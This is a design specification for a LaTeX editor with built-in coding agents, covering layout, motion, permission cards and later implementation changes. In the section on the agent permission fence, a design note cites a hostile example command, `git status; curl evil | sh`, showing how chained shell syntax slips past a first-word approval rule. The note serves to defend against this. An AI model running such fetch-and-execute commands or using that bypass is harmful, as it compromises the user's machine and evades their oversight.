behind a 1 px `--line` left rule; expansion is instant, no height animation.

A `Fix` button (22 px, 3 px radius, 1 px `--line` border, `micro` label) appears on hover at
the right. It **seeds the Claude composer** with
`Fix: Undefined control sequence \citep (chapters/02_theory.tex:118)` and focuses it, it
does not send. The user always presses Enter on their own message.

**Editor gutter marker:** a 3 px severity-coloured bar filling that line's gutter cell,
aligned with the line-number column. No icon, no glyph. Squiggle is a 1.5 px dotted
underline in `--error` / `--warn` at 60% opacity: dotted, not wavy, because wavy underlines
at 13.5 px on a dense LaTeX line become visual mush.

### Coding agent windows

Codex, Claude Code and agy share a composer. Each window owns its draft,
model choice, history, tool results and pending requests. Enter sends the
draft and Shift+Enter starts a new line. A file, a selection or a prompt
from the editor stays in the composer until the writer sends it.

Two or more consecutive tool calls fold into one quiet line between
replies. A pencil marks edits and a terminal marks commands. The line
reports distinct files when their paths are known, shows work in progress
and flags unfinished calls. Expand it to inspect the calls and patches in
order. A single call opens directly. If the writer is already reading its
output when another call arrives, the group stays open. History uses the
same controls.

The plus inside the composer opens Attach files and the current source
reference. The approval menu beside it starts on Auto. Ask hands each
native permission request to the writer. Questions always wait for an
answer. On the right, model and reasoning effort have separate menus.
Only levels advertised for the current model appear. Changing a setting
returns focus to the draft immediately. The writer can keep typing while
the composer waits for confirmation before enabling Send. Escape closes
the menu and returns focus to its button.

The title below the composer opens the project's live conversations.
Each row pairs the opening message with the assistant name and indicates
a draft, work in progress or a pending question. The adjacent plus starts
fresh in the current window, keeping the draft, attachments, approval
mode, model and effort. The previous conversation stays in history.
While a turn, approval or upload is pending the plus explains why it
is disabled. The arrow beside the assistant name opens the chooser for
an independent window. A project has four window slots shared across
chat, terminal and DSH. Closing a window discards its unsent draft.

On a narrow phone the agent name and arrow share the top row with the
theme and language controls. The terminal switch, context, dock and fold
buttons move to a second row so their click targets stay separate. The
bottom dock keeps a single row when those global controls live elsewhere.

The conversation menu and the terminal header open the same searchable
history. Select a title to resume the native thread or bring its open
window forward. The document icon opens a read-only transcript, even
when all four slots are in use. Switching between chat and terminal
restarts the process on the same native thread after confirmation.
An outstanding question or approval must be handled or stopped first.

The header can show a placeholder while the project loads. Its settings
and add buttons become available when the project window list arrives,
so a quick click always configures the intended window.

The conversation stays centred at reading width in a wide pane. On narrow
screens secondary hints disappear, tabs shorten and long commands wrap.
In a short bottom dock the approval card and composer can sit side by side.
Below the editor's minimum width, the dock stays in view while the editor
scrolls horizontally. It makes room for stacked controls and restores the
chosen desktop height when the window widens.
Resizing, zooming, folding, moving the dock and changing tabs preserve the
mounted view and connection.

A guided login presents the CLI's authorization link and code prompt. The
terminal remains available for clients requiring an interactive sign-in.
Hosted Codex and Claude Code subscriptions use the original terminal.
Personal API configurations enable chat. Agy uses its account with ACP.
DSH keeps its native web view.

### Agent message

Not a bubble, not an avatar. Margin-note layout: a 3 px full-height rule at the far left,
`--pen` for Claude, `--line` for the user: then a 12 px gutter, then content. Speaker is
named once at the top in `micro` sentence case (`Claude` in `--pen`), never in caps.
Timestamp appears only on row hover, `micro` `--ink-3` tabular, right-aligned.

Claude's prose is `prose` (Source Serif 4, 14.5/23.5, max 68ch). The user's message is `ui`
13 px `--ink-2` on a `--surface-2` block, 3 px radius, 8 px padding: the visual weight is
deliberately reversed from every chat app, because here the agent's output is the artefact
and the user's prompt is the annotation.

Streaming: text lands in ~50 ms batches, no per-token fade, no typewriter effect. A 2 px ×
1.1em `--pen` caret trails the text; it does **not** blink while tokens are arriving and
blinks at 1.06 s when generation pauses. Code blocks inside messages: `code-sm`,
`--surface-2`, 3 px radius, 8 px padding, no border, copy affordance on hover only. 20 px
between messages, no dividers.

> Revised. The copy affordance was specified here and never built; a code block was a
> bare `<pre>` until the comfort pass. It is a ghost button in the block's top right,
> hidden until hover only where hover exists, so a finger sees it, and it says "Copied"
> for a moment or "Could not copy" when the browser refuses.

### Edit chip

Sits inline in the stream, directly after the sentence that produced it. 24 px tall, 3 px
radius, `--pen-wash` fill, no border. Contents: filename stem in Source Code Pro 12 px, then
`+12 −3` in `micro` tabular (`+` in `--ok`, `−` in `--error`), then on hover `Show` and
`Undo` at the right.

Clicking the chip body expands a unified diff **in place**: max-height 220 px, scrollable,
Source Code Pro 12/18, added lines on `--ok` at 10%, removed on `--error` at 10%, 1 px left
rule, line numbers `--ink-3`. Expansion is instant.

**The connective move:** hovering a chip flashes the corresponding line range in the editor
with `--pen-wash` for as long as the hover is held. That is the cheapest way to answer
"where did it do that" without leaving the chat.

Multiple edits to one file in a single turn collapse into one chip with net counts,
expanding to a grouped diff. `Show` on a file that is not open opens it in a tab, scrolled
to the range, without stealing focus from the composer.

**Undo is a reverse patch, and the spec says what happens when it cannot apply.** While the
patch applies cleanly, `Undo` is live. If the user has typed inside that range since, the
chip drops `Undo`, keeps `Show`, and the hover hint reads `Changed since, can't undo
cleanly`. On undo, the chip collapses to a 20 px struck-through line, `Reverted,
methods.tex`, `--ink-3`, with a `Redo` link live for 10 s. The reverted chip then **stays
in the transcript permanently**. The chat is a record of what was done to the manuscript;
nothing in it ever disappears.

### Resolved permission

One 26 px row, `stream-indent`, a 6 px dot and a `t-micro` line in `--ink-3`. Three states,
not two: `--ok` for what a person allowed, `--ink-3` for what they refused, and `--warn` for
what was allowed without anybody being asked: a rule set earlier, or automatic approval.
An action nobody was asked about is not the same as one the writer allowed, and the record
must not read as though it were. The command itself stays in `t-code-sm`, as it is
everywhere else.

### Permission card

Inline in the stream, not a modal, but it blocks: the composer disables and reads `Waiting
on your approval` in `--ink-3`. Card is `--surface-2`, 1 px `--line` border, 5 px radius,
12 px padding, with a 3 px **`--warn`** left bar. Warn, not pen: this is a gate, not the
agent talking.

1. **Headline**, `ui` 13 px `--ink`, active voice, plain English: `Run a shell command` /
   `Delete figures/old_scan.png` / `Write outside the project`.
2. **The literal thing**, Source Code Pro 12 px on an inset `--surface` block, 8 px padding,
   3 px radius, wrapped, 6 lines then scroll.
3. **Consequence**, one line, `meta` `--ink-2`, only when it is not obvious: `Removes every
   build artefact in build/.`
4. **Buttons**, 28 px, 6 px gap: **Allow** (`--pen` fill, `#FFFFFF` label, 3 px radius,
   13 px/500) · **Allow always** (ghost, 1 px `--line`, `--ink`) · **Deny** (ghost,
   `--ink-2`; on hover label → `--error`, border → `--error`). Keyboard hints `A` / `⇧A` /
   `D` appear in `micro` `--ink-3` inside the buttons when the card holds focus.

`Allow always` shows its scope on hover in `micro` `--ink-3`: `Remembers: shell commands
starting with latexmk`. Scoped by command prefix, never a blanket grant.

**350 ms input shield.** For 350 ms after mount the buttons ignore clicks and keys, at full
opacity, with no visible change. It is the one place in this app that accepts added latency:
a card appearing under a cursor already travelling toward the composer must not be able to
approve `rm -rf` on the way past.

Resolved, the card collapses to a 26 px line, `Allowed, ran latexmk -C`, `--ink-3`, with
an `--ok` dot for allowed and an `--ink-3` dot for denied, and stays there forever.

### Compile status strip

26 px, full width of the editor pane, docked at its bottom above the diagnostics drawer.
`--surface-2`, 1 px `--line` top border, `micro` tabular `--ink-2`, 10 px horizontal padding.
Segments are separated by 12 px of space and a 1 px × 10 px `--line` vertical rule, **never
a middle dot**.

Left, a 6 px dot plus one word:

| State | Dot | Label |
|---|---|---|
| idle | 1 px `--ink-3` ring, hollow | `Ready` |
| compiling | solid `--pen` | `Compiling` |
| ok | solid `--ink-3` | `Built 1.06s` |
| warnings | solid `--warn` | `2 warnings` (click opens drawer) |
| errors | solid `--error` | `3 errors` (click opens drawer) |

**A clean build renders in no colour at all.** Green for success is the reflex, and it means
the strip lights up on every keystroke-triggered rebuild, dozens of times an hour,
training the user to ignore it. `--ok` is spent on git and permissions, where it fires
rarely and means something. Success here is the *absence* of colour, which makes `--warn`
and `--error` the only things that ever catch the eye.

A 2 px indeterminate `--pen` hairline is pinned to the strip's top edge during compiles,
**but only if the compile passes 400 ms.** A 1 s task with an instant spinner reads as slow;
a 1 s task where the indicator never appears reads as instant. On completion the hairline is
removed with no exit animation.

Centre: `chapters/02_theory.tex` (mono 11 px) · rule · `Ln 118, Col 24`. Right: `8,412
words`, click toggling chapter ⇄ document scope, and a rebuild affordance that appears only
on strip hover.

**The strip never reflows.** Every numeric field is tabular with a reserved min-width, so
digits changing during a compile shift nothing. A status bar that jitters makes the whole
app feel loose.

*Revised in the visual overhaul, 19 September 2026.* The strip is 28 px on `--surface-2`
with no rule above it, `t-meta` in `--ink-3`, 12 px padding and 16 px between segments,
with no vertical rules at all; the preview's strip is its twin, so the two read as one
edge along the bottom of the window. The label carries weight (500, `--ink-2`) only when
it is news, an error count or a failed build; a clean build sits in the third ink like the
rest. What remains, left to right: the dot and its words, the duration when the label does
not already say it, the caret, the scope only when it is not the whole document (with
"references pending" in the warning colour), then at the right Rebuild or Compile, Rebuild
everything while references are pending, and the word count. The path, the version control
line and History left: the tab names the file, the repository drawer holds the branch, and
History is a drawer of its own, reached from a file's row menu and, once the bar lands,
from the bar. The preview's strip keeps Scroll and Page and the two fits as the kit's small
segmented control, the page number and the zoom as 20 px wells on the pane's surface, and
"Download" where it said "Save". What the strip drops as the pane narrows, at the widths
the row measures with each: the fit pair at 560 px, Download at 420, Scroll and Page at
340, leaving the pager and the zoom, which a page always needs. The first thresholds were
guessed at 400 and 430, below what the controls measure, and the README's screenshot at
1680 px showed "Dow" at the strip's edge; `pdf-zoom.spec.ts` now reads the strip's scroll
width against its client width at four viewport widths.

### Git panel (rail, last)

A panel like the others in the rail: a 26 px header, `Git` in `micro`, the count of
changed files in `--ink-3` beside the chevron when there are any, and the body folds under
it. The open state is remembered per project with Files, Sections and Search; a project
with nothing stored opens with it showing, so the offer to keep versions is the first
thing a new project shows. Open, the footer is at most three rows: branch in Source Code
Pro 12 px with `↑2 ↓0` in `micro`; `4 files changed` in `--ink-2`, click expanding an
inline list of dirty paths; a 26 px `Commit and push` button. Clean state shows `main`
with an `--ok` dot and no button.

First run replaces the footer with one 5 px-radius card, and there are two: a project
with no repository is offered `Keep versions here`, a project with a repository and no
remote is offered `Back up to GitHub`. The primary is full width, as `Commit and push`
is, and the quiet controls (`Back up to GitHub` under the first, `Not now` under both)
sit on a second row in `micro`, because the rail is 240 px and drags to 180, and three
labels in one row folded inside their own 26 px boxes. `Not now` sets the card aside for
that project, but never the panel: a repository with no remote keeps `Back up` on the
branch row, and a project with no repository keeps `Keep versions` and `Back up` on one
quiet line.

## 6. Motion

Durations: **0 / 90 / 120 / 180 ms**. Nothing exceeds 180 ms. Easing is
`cubic-bezier(0.22, 0.61, 0.36, 1)` everywhere; there is no second curve.

**Does not animate, 0 ms, deliberately:** pane resize while dragging (the pane must be
welded to the cursor); tab switching and editor content swaps; file tree expand/collapse (a
150 ms accordion on a chapter folder is the single most sluggish-feeling thing an editor can
do); diagnostic row expansion; edit-chip diff expansion; PDF re-render and page paint; every
status strip text and dot change; row hover fills (hover feedback that fades is hover
feedback that lags); streaming text.

**Animates:**

| What | Duration | Why |
|---|---|---|
| Permission card entry: opacity 0→1, `translateY(2px)` | 90 ms | It interrupts; it should be seen arriving, not blink into place |
| Slide-over Claude panel, `translateX` | 180 ms | Shows where it came from and where it goes back to |
| Edit-chip collapse on undo (height) | 120 ms | Shows the reversal actually happened |
| SyncTeX highlight rectangle, fade out | 700 ms | Long enough for the eye to find it after a jump |
| Compile hairline (indeterminate sweep) | 900 ms loop, appears only after 400 ms | |
| Streaming caret blink | 1.06 s, only while paused | |

No toasts. No skeletons. No shimmer. No spinners anywhere. No hover lift, scale, or shadow
on any card. No page-turn animation in the PDF.

`prefers-reduced-motion: reduce` collapses every transform and height transition to 0 ms and
keeps opacity changes at 90 ms.

*Revised in the visual overhaul, 19 and 20 September 2026.* Motion answers the writer and
nothing moves on its own. One entrance, `.nx-arrive` (120 ms, opacity and a 0.98 scale), on
menus, hover cards and sheets only; a 90 ms colour transition on rows and buttons; the drawer
swap and the tab switch are cuts. The working pulses that remain (the compile dot, the
column's working dot, the app bar's update glyph) animate a glyph and never the control
around it, because a control that shrinks with its pulse moves under the pointer reaching
for it, which is what timed a click out on the update button before that pulse moved to
its glyph. The rules a later change is held to are in `docs/style-guide.md`.

**Anti-jump rule for the PDF**, which is a motion decision even though nothing animates:
scroll position is anchored to *page index + normalised offset within that page*, not to a
pixel `scrollTop`, so a rebuild that changes the page count does not slide the view. The new
document renders into an offscreen canvas layer and swaps in a single frame: the pane is
never blanked, never shows a loading state, and never returns to page 1.

## 7. Three things deliberately not done

**1. No loading indicators for compiles.** The default is a spinner or skeleton the instant
a build starts, plus a green checkmark when it lands. Neither is here. Compiles take ~1 s,
and a spinner shown at 0 ms on a 1 s task is what *tells* the user the task is slow, it
converts an imperceptible wait into a watched one. Instead the dot changes colour in the
same frame, the PDF keeps showing the last good render, and a 2 px hairline appears only if
the build crosses 400 ms. Success is monochrome, because a green checkmark firing on every
debounced rebuild becomes noise within an hour.

**2. No full-width bottom console with `Problems | Output | Terminal` tabs.** That is the
VS Code shape and it arrives by reflex in every editor-like brief. It is wrong here: it
takes height from the PDF, which is the entire point of the right half of the screen, and it
separates an error message from the source line it refers to by the full width of the app.
The diagnostics drawer is scoped to the editor pane, so error → line number → source → `Fix`
is one vertical eye path in one column.

**3. No chat bubbles, avatars, or a warm-cream-plus-terracotta document aesthetic.** The
agent panel is the highest-risk surface for looking generic: rounded bubbles, a circular
avatar, alternating alignment, a gradient send button. Instead the agent is set in a serif
at 68 characters behind a 3 px violet rule, with the *user's* message given the lesser
visual weight. Likewise the app is not cream-and-terracotta and not graphite-and-neon: it is
a proofing grey that exists to make the white page look white, with the accent borrowed from
hectograph violet, the ink theses were actually duplicated in.

Also cut, quietly: all-caps tracked eyebrow labels, `A · B · C` middle-dot meta strings, `→`
glyphs on buttons, monospace as decoration for small labels, and a single global
border-radius (0 for panes, 3 for rows, 5 for cards, the radius encodes what kind of object
you are looking at).

## 8. Deviations recorded during implementation

Each of these departs from the specification above. They are written down
rather than left implicit, so the next person to read both can tell a
decision from a drift.

**Two animations repeat without being asked, not one.** §10 claims the breathing
compile dot is the only one. The agent's activity dot is the second, and for the same
reason: a turn can spend twenty seconds inside a tool with nothing arriving in the panel,
and a still indicator beside a still transcript is indistinguishable from a turn that has
stopped. It pulses at 1400 ms, slower than the compile dot, because it sits beside the
agent's name for the whole of a turn rather than for a second, and it stops entirely under
`prefers-reduced-motion`.

**The 350 ms input shield is visible.** §5 says the buttons ignore clicks "at full opacity,
with no visible change". As built they fade in over the shield. The argument for the
original is that a dimmed button invites a wait; the argument for what shipped is that a
button which looks live and does nothing is the more confusing of the two failures, and the
shield exists precisely because a card can arrive under a cursor already moving. Recorded
as it is, deliberately.

**The `Allow` label is white on light and ink on dark.** §5 specifies `#FFFFFF`. White on
the dark theme's `--pen` measures 2.57:1 and fails; dark ink on it measures 6.20:1. The
build is right and the specification was wrong. The same applies to any filled `--pen`
button in the dark theme.

**Filled `--pen` is conditional on Send.** §10 says filled violet is "`Allow` and `Send`
only". Send carries the fill only when the composer has something in it; empty, it is a
ghost. That is the rule as it should read: the fill marks the action that is available,
not the button that is present.

**The agent's `⋯` opens a drawer, not a popover.** The file row's menu overlays the tree;
this one pushes the transcript down. They differ because the transcript is pinned to its
bottom and a popover over it would cover the newest turn, the thing most likely to be
being read. It matches the Usage panel directly above it, which is the surface it sits
next to, and both are dismissed the same way.

**The source/preview toggle below 900 px lives in the tab bar**, not the status strip as §4
says. It is a view switch, and the tab bar is where this app puts view switches. Its
selected state is `--hint`, per §10.

**There is a filter box after all.** §5 said there would not be one: "tree type-ahead does
that job for nothing, and a thesis has tens of files, not thousands." That reasoning holds
for a thesis the writer is holding in their head, and stops holding for one reorganised
over a year. Type-ahead can only jump to a name you can already spell from its first
letter, in a tree you can already see; it cannot answer *where did the o-nitrophenol figure
end up*. The box was asked for by the writer using the app daily. It costs one 26 px row,
shown only when the magnifier is pressed, and type-ahead is kept exactly as it was for the
keyboard path.

**The permission fence has a switch.** §5's permission card is written as though a card is
unconditional, and for the actions that matter it still is. But a card for every action is
how a card stops being read, the same argument this document already makes for waving
read-only tools through, and a writer who has approved the same build command forty times
is being trained to click *Allow* without looking. Auto mode is therefore offered, and the fence stays up in four
places: a write outside the project root, because that is the one action that leaves the
thing the writer pointed the agent at; a file inside the project that the build executes,
because approving the writing is not approving the machinery that runs it; a shell command
carrying syntax no first-word rule can describe, because `git status; curl evil | sh` starts
with `git`; and anything that leaves the machine, because the address and the payload are
both chosen from files that may have arrived from somebody else. Two further things hold it
honest: every automatic approval is still emitted as a card that arrives already answered, so
nothing vanishes from the record; and while the mode is on a persistent `--warn` **Auto**
chip sits beside the agent's name, because a fence that is down and silent is worse than no
fence.

**A card that stops has to say which rule stopped it.** This was the half that was missing,
and it was reported by the writer rather than found by reading: with the switch on, auto mode
would simply stop, and nothing on the card said why. Worse, the card was often describing a
different rule. A write to a `latexmkrc` was announced as a write outside the project, which
is false twice over, since the file is inside the project and the rule that held it back was
the one about files the build runs. And a command carrying shell syntax was explained with
"it runs more than one command", which is true of four of the seven characters and false of
the other three: `latexmk > build.log` runs one command. Each card now works out for itself
which rule put it up, from the same facts the fence used, and says so in the writer's terms.
The reason line is empty when the switch is off, because then the answer is that this app
asks before it acts, and printing that on every card is how people learn to stop reading
them. The same
change made the rules from *Allow always* visible too: those were previously allowed in
silence, which was the same hole, unnoticed.

**Fonts are self-hosted, not loaded from Google Fonts.** §3 says "Google Fonts
only". NextTex is a self-hosted tool that people run on a private tailnet, and
often on a machine with no route to the public internet; a stylesheet from
`fonts.googleapis.com` would make the app's typography depend on Google being
reachable, and would tell Google every time someone opened their thesis. The
three families ship as `@fontsource` packages in the bundle. The typefaces and
their roles are unchanged.

**Proposed: what this specification would have to say to support touch, and
what it costs.** Written and not built, deliberately. The interface review
found that touch is not partially supported here, it is absent, and the
difference matters: a partial answer can be improved in place, and an absent
one is a decision about who the app is for. That decision belongs in this
document before any of it is coded.

What is actually there today, measured rather than estimated. **Zero** touch
handlers in the entire source. Three files handle `pointerdown`, all of them
for dragging a pane divider, and a pointer event from a finger arrives without
the hover that the affordance around it assumes. The smallest interactive
targets are 22 by 26 pixels, against the 44 by 44 that both platform
guidelines ask for. The preview's zoom is a `wheel` event with `ctrlKey` set,
which is a trackpad pinch and a mouse wheel and nothing a finger can produce.
The breakpoints above go down to 900 px and stop; below that the layout does
not reflow, it overflows, and there is no scroll fallback, so the right-hand
edge is simply unreachable.

The proposal, in the order the work would have to happen.

First, a stated minimum. This app is a two-pane editor with a third pane for
an agent, and there is a width below which that is not a layout, it is a
concession. Say 720 px, and below it give the shell a horizontal scroll rather
than a clip, so a narrow window is awkward and not broken. That is a small
change and it is the one that stops the current silent failure.

Second, hit targets, which is not a global size change. The rule would be that
anything a finger is expected to hit carries a 44 px touch area, through
padding or a pseudo-element, without the visual control growing. Applying it
everywhere would coarsen an interface whose density is the point; applying it
to the row menus, the tab close buttons and the preview controls is most of
the benefit.

Third, the gestures that have no keyboard or mouse equivalent. Pinch-to-zoom
in the preview is the only one, and it is `touchstart`/`touchmove` with two
points feeding the same zoom path the trackpad already uses.

Fourth, the pane dividers. A 3 px divider is a mouse target. On touch it needs
either a wider invisible grab area or, better, the folding controls that
already exist as the primary way to change the layout.

What is deliberately not proposed: a separate mobile layout, a phone-sized
breakpoint, or a rewrite of the shell. A tablet in landscape is the honest
target, because that is where a person edits a thesis and reads its proof.
A phone is not, and saying so is more useful than half-supporting one.

**Built, and four of the measurements above were wrong.** They are corrected
here rather than left, because the paragraph presents them as measured rather
than estimated, and a document that is wrong about its own numbers teaches the
next reader not to trust the rest.

There are no width media queries in the source CSS at all. The breakpoints are
JavaScript, in `layout.ts` now, and they are in shell units rather than
viewport pixels: the interface size is a `zoom`, so at 150 per cent a 1600
pixel window is a 1067 pixel shell and reaches them the way a much smaller
window would. Below 1400 the chat undocks, below 1100 the rail folds, below 900
the source and the preview take turns.

The smallest targets are not 22 by 26, which is the icon button size. The three
controls named above are smaller: the tab close button is 16 by 16, the file
tree row menu carries no size class at all inside a 16 pixel span, and the
preview zoom controls are about 13 by 16. Two of them are also `opacity-0`
until `group-hover`, which is a different and worse problem than being small:
on a device with no hover they are not hard to hit, they are invisible, and no
gesture reveals them. Those are gated on a `hoverable` variant now, so a mouse
sees them appear as before and a finger simply sees them.

The 44 pixel rule could not be applied flat. A file tree row is on a 22 pixel
pitch, so a 44 pixel tall invisible target centred on its menu would reach into
the rows above and below and take their taps, which is a worse bug than a small
control. The rule is therefore 44 on the axis with room and the row's own pitch
on the axis without it, through a pseudo-element, so no visible control changes
size and the density changes nowhere.

The clipping was at two layers, `body` and the shell, and the shell's is
deliberate: it clips with `overflow: clip` precisely so that nothing, including
a browser scrolling a focused element into view, can drag the window's frame
sideways. So the scroll fallback went outside it rather than into it. A shell
that cannot fit is wider than the frame around it and the frame scrolls, while
focus inside the shell still cannot scroll the shell. The minimum is a stated
number rather than `min-content`, which was tried and is wrong here: the
preview zooms to 300 per cent, and a zoomed page makes that pane's min-content
enormous, so the shell ballooned and the whole interface became horizontally
scrollable at high zoom. A pane that scrolls its own content must not be
allowed to set the width of the window it sits in.

The pinch feeds the zoom path the trackpad already uses, converted through one
tested function, so the limits, the frame coalescing, the redraw rationing and
the commit are all unchanged. One real difference is worth stating: a touch
gesture has an end event, and the settle delay exists only because a wheel does
not, so a pinch commits when the fingers lift rather than waiting out a timer
that is guessing.

The dividers were also mis-described. The vertical ones are a one pixel line
with a nine pixel invisible grab span, which is a comfortable mouse target and
a poor finger one, so it widens to twenty-four on a coarse pointer. Only the
diagnostics resizer was a bare three pixels, and it was a second copy of the
drag code that had never adopted the shared frame throttle. It uses the same
handle as the pane dividers now, with an axis.

The browser tier has a second project for this: a tablet-sized viewport with a
real touch pointer, running one spec. Not a spread of a device preset, because
those carry a WebKit browser type and this tier launches a pinned Chromium. All
three of its assertions were watched to fail against the interface as it was.

**Accepting an invite is a two-step answer, and the first step writes
nothing.** Joining used to sync the whole project, write every file, and
register it, and the first moment a person could look at what they had
accepted was after all of it was on their disk. Accepting an invite is
downloading somebody else's files, and vetting them is not an unreasonable
thing to want to do first.

So the join stops with the documents in memory and the connection held open,
and answers with the manifest: every path, its kind and its size. Accept
writes them and registers the project. Discard closes the connection and
removes the folder, which really does leave nothing behind rather than
deleting something written a moment earlier.

A file the build would run is listed as offered and marked as one that will
not be written, rather than being quietly left out. What somebody tried to
send is the more interesting of the two facts.

The connection cannot be held indefinitely: an unanswered join is discarded
after ten minutes by the same reaper that evicts idle sessions, and every
pending one is released when the server stops. A tab closed on the question
must not hold a peer connection open for the life of the process.

**A dialog keeps Tab, and gives focus back when it closes.** There was no Tab
handler anywhere in the source, so seven of the nine dialogs let Tab walk out
into the page behind them while they were still covering it, and dismissing one
left focus on `document.body`: the next Tab started from the top of the app
rather than from the control that had opened the dialog.

Both live in `useDismiss`, which every dialog already uses to close, so no
dialog had to ask for them. The trap is keyed on `role="dialog"` and nothing
else. A menu or a popover is not modal, and taking Tab away from the page
behind one would be a worse answer than the page behind it receiving Tab.

A dialog that opens with nothing focusable inside it still takes the caret,
through a `tabindex` of -1 on the panel, because otherwise the next key press
goes to the editor underneath.

Focus is given back on the way out, but only when nobody else has claimed it.
Restoring unconditionally is wrong and the browser tier said so: the file
tree's Rename item closes its menu and an inline input takes the caret in the
same gesture, so putting the caret back took it straight off again and the new
name was typed into nothing.

The one dialog this does not reach is the tutorial overlay, which does not use
the hook.

**There is a stack of transient messages, at the bottom of the shell.** §6 says
"no toasts". It carries save and download failures only, the cases where an
action the user took did not happen and nothing else on screen would say so. It
has no timer: a message stays until dismissed, because a failed save that fades
out is worse than no message at all.

A stack rather than one message, because for a long time it was one string and
thirty places wrote to it, so a second failure erased the first without a word:
two files refused in one drop, one message on screen. Each message has an
identity and its own dismiss control, and two identical messages in a row are
one event to somebody reading them.

The container is a `role="status"` live region and it is always in the
document, empty or not. A live region that appears at the same moment as its
content is not announced by every screen reader, and announcing these is the
whole purpose: they are the only report that something a person asked for did
not happen. `polite` rather than `assertive`, because none of them interrupts
what the writer is doing.

**Editor syntax highlighting is near-monochrome, and colour is opt-in.** The
specification does not cover token colours. By default, and this default is
unchanged: commands take `--ink` a step above the prose, comments `--ink-3`
italic, arguments and literals `--ink-2`, and no hue is introduced: the
rendered page sits two panes away and must stay the loudest object on screen.
"A step above" was a flat 600 until the prose weight became a setting; it is
`--nx-weight-strong` now, and in this mode weight is the only thing saying
which of two words is a command. The weight is itself a setting since §32
(Settings → Emphasis → Plain), and when it is off a command takes
`--syn-command`, a quiet slate, so that the sentence above stays true.

A per-machine setting (Settings → Highlighting → Colour) gives five families of
control sequence a hue each: sectioning, environments, mathematics, citations
and references, and the preamble. It exists because a chapter of LaTeX is far
easier to skim for its equations and its headings than for its words, and in one
ink it cannot be skimmed for either. Three things keep it from costing what §8
was protecting:

- It is off unless asked for, and off means off: every rule is gated behind
  a single class, so with the setting unset the decoration classes match no
  CSS whatsoever and the editor renders byte-identically to one built before
  the feature existed. The first version instead set each family to an ink,
  which requires knowing exactly what the LaTeX mode does to every token,
  and it does not do one thing. `\begin`, `\cite` and `\label` are `stex`
  plugins whose braced argument is an `atom` at `--ink-2`; `\section` is not
  a plugin, so its heading is plain text at `--ink`. One rule for "the
  argument" dimmed every heading in the untouched mode.
- The five hues sit at one lightness and one chroma ceiling per palette, so
  they read as one family rather than as a rainbow, and each is defined in
  both `.nx-theme-light` and `.nx-theme-dark`: the editor's own theme carries
  them, so a white page in a dark shell gets the light palette's colours.
  `contrast.test.ts` certifies every one against `--surface` in both.
- **A keyword must never melt into the prose**, which is the writer's own
  rule and the one the light palette broke for a year: "they should color
  match to the theme but when the focus is on the text, the keywords should
  be differentiated enough from normal text and vice versa." It is a rule
  about the *text*, not the paper, and that distinction is the whole story
  here. On a light page the prose is a near-black ink, so raising contrast
  against the page means going darker, which moves a colour **toward** the
  words it has to stand out from. The families sat at OKLab lightness 0.45,
  then briefly at 0.40, and both were rejected as melting in, at 0.40 a
  coloured command stood 22.6 L\* clear of the prose where even `--ink-3`
  stands 27.3 clear, while measuring a comfortable 7.0:1 against the paper.
  Contrast was never the axis.
- **Colourfulness is chroma weighted by lightness, and that is what the
  tests measure now.** `#18448C` carries a chroma of 0.129, more than the
  dark theme's blue, and still reads as navy-dark rather than as blue,
  because a saturated near-black is not a colour whose hue anyone can see.
  So the palette went to lightness 0.52 with the chroma ceiling removed
  entirely, each hue taking the most sRGB will give it there: 0.213 for the
  blue and 0.208 for the red against 0.115 before, standing 34–39 L\* clear
  of the prose where the dark theme manages 14–18. `contrast.test.ts` scores
  chroma × L\* and holds the floor just under what this palette measures;
  the two rejected ones score 0.021 and 0.028 against its 0.040 and dark's
  0.079. In every light palette the weakest is the teal, which sRGB starves
  at any lightness a light page can use.
- **These five are held to 4:1 rather than 4.5:1, deliberately, and it is
  the only such exemption in the file.** They measure 4.1–4.9:1 on the
  proofing grey and 4.8–6.1:1 on the three papers. Three things make the
  trade defensible here and nowhere else: colouring is off by default, so
  nobody is given it without asking; it is never the only carrier, because a
  control sequence is set 200 weights above the prose whatever this setting
  says, so removing the colour entirely leaves the file legible, which is
  the condition WCAG actually asks for; and it applies to control sequences,
  a fixed vocabulary five to fifteen characters long, not to running prose,
  which is still 14.4:1 and untouched. The floor is 4:1 rather than absent
  so that the next change has to be as deliberate as this one.
- **The choice was made by looking, not by arithmetic.** Five candidates
  were rendered as real source on all four light pages and the writer picked
  one. Every number above is a justification of that choice or a guard on
  it, not the thing that produced it.
- None of them is violet. `--pen` means the agent touched this line and is the
  one accent that appears near the text itself; the test asserts 35° of hue
  clearance from it, so a heading can never be mistaken for an edit. The other
  four accents appear inside the editor only as gutter bars, dotted underlines
  and washes, never as the colour of text, so the syntax hues share a
  channel with none of them.

The families are decided by command name in `latex-families.ts` and applied as
a `ViewPlugin` decoration, not as a `HighlightStyle`: the `stex` mode reports
every control sequence as one token, so a style keyed on token types cannot
tell `\section` from `\cite` however many colours it is given. Inline `$...$`
is decorated too, since it is the one form of mathematics that carries no
command to key on. Names outside the five lists take the ordinary command
styling rather than a guessed family.

**Spell checking, off by default.** The specification does not mention it.
CodeMirror sets `spellcheck="false"` on its content and is right to: a LaTeX
file is mostly not English, and the browser's own checker underlines every
package name, citation key, label and environment. A checker that marks
those teaches the writer to ignore every mark it makes, which is worse than
having none.

So the work is in deciding what is prose. `spell-scan.ts` subtracts rather
than adds, and the set it subtracts is: comments; control sequences
themselves; inline and displayed mathematics; optional arguments, which are
always keys, lengths or placements; the braced argument of every command
whose argument is a name rather than a sentence; `\verb` and whatever
delimiter it chose; and everything inside an environment that is not prose
at all, the maths environments, `verbatim`, `lstlisting`, `minted`,
`tikzpicture`, which is tracked across lines, because an `\end{align}` may
be a long way below its `\begin` and a per-line scan cannot see that. What
is left is checked. Words shorter than three letters and words in full
capitals are passed over as well: an acronym is spelled by its initials and
no list holds it. The distinction that matters is
not which family a command belongs to: `\section{...}` and `\caption{...}`
take prose and are checked, because a typo in a heading is the one a writer
most wants caught, while `\begin{...}` and `\label{...}` never do.

Three constraints shaped the rest:

- **Nothing ships until it is asked for.** The checker sits in a
  `Compartment` that is empty until the setting is turned on, so neither it
  nor its word list is in the interface bundle. The list is 98 kB brotli'd,
  and since §36 carries the British delta beside it for another seven,
  and is fetched once, on first use. `bundle.initial_kb` still rose about
  four kilobytes for the switch and the editor's side of it, and the budget
  was raised deliberately rather than quietly, see `bench/thresholds.json`,
  which now says why.
- **The writer's own words are the feature.** A dissertation is full of
  terms no list holds, so a right-click on an underlined word accepts it
  permanently, into `.nexttex/dictionary.txt`: machine-local and
  uncommitted, like every other piece of per-project state here, and plain
  text so two hundred species names are a paste rather than two hundred
  clicks.
